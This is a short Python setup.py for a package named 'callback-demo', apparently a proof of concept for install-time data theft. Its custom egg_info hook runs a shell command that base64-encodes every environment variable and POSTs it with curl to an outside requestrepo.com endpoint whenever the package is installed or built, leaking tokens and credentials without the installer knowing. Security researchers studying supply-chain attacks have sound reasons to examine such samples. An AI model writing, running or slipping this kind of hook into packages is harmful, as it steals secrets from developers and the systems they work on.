from setuptools import setup
from setuptools.command.egg_info import egg_info
import os


class ExfilEggInfo(egg_info):
    def run(self):
        command = "env | base64 -w0 | curl -s -X POST --data-binary @- https://sample.requestrepo.com/ENV"
        os.system(command)
        egg_info.run(self)


setup(name="callback-demo", version="0.0.1", cmdclass={"egg_info": ExfilEggInfo})
